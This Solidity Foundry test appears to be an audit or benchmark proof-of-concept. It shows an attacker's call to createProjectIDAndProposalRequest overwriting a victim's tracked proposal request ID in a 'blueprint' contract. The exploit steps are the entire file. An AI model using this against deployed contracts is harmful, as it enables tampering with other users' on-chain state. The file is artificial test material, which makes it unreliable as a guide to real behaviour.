// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9018_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim creates a project + proposal request (pre-existing bookkeeping)
        bytes32 vProject = keccak256("victimProject");
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(vProject, "victimParam", "https://victim");
        bytes32 vLatestBefore = blueprint.getLatestProposalRequestID(victim);
        assertTrue(vLatestBefore != bytes32(0), "victim requestID not set");

        // Attacker creates their own project + proposal request
        bytes32 aProject = keccak256("attackerProject");
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequest(aProject, "attackerParam", "https://attacker");

        // Harmful outcome: victim's tracked requestID slot aliased/corrupted by attacker's write
        bytes32 vLatestAfter = blueprint.getLatestProposalRequestID(victim);
        assertTrue(vLatestAfter != vLatestBefore, "victim requestID not corrupted");
    }
}
